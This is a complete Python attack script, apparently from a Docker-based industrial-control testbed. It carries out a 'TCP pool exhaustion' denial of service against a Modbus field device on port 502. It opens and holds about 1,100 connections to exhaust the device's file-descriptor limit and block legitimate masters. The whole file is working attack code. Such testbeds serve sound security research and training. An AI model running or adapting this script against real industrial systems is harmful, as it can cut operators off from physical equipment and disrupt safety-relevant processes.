"""
TCP Pool Exhaustion (T10) interruption attack.

Open and hold a large number of TCP connections to exhaust file-descriptor table.
Only work if master has no current session with the server: needs to be restarted manually
using i.e. docker restart modbus-master
"""
import socket
import time

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MODBUS_PORT = 502

MAX_CONNECTIONS = 1100      # something above the field device's ~1024 file-descriptor limit


def main():
    sockets = []
    print(f"opening connections to {SERVER_IP}:{MODBUS_PORT} until it stops accepting ...")
    try:
        for _ in range(MAX_CONNECTIONS):
            try:
                sockets.append(socket.create_connection((SERVER_IP, MODBUS_PORT), timeout=2))
            except OSError as exc:
                print(f"field device stopped accepting connections after {len(sockets)} ({exc})")
                break
        else:
            print(f"opened all {len(sockets)} connections without being refused")

        print(f"holding {len(sockets)} connections open: the field device can't accept new ones")
        while True:
            time.sleep(5)
    except KeyboardInterrupt:
        pass
    finally:
        for s in sockets:
            s.close()
        print("released all connections")


if __name__ == "__main__":
    main()
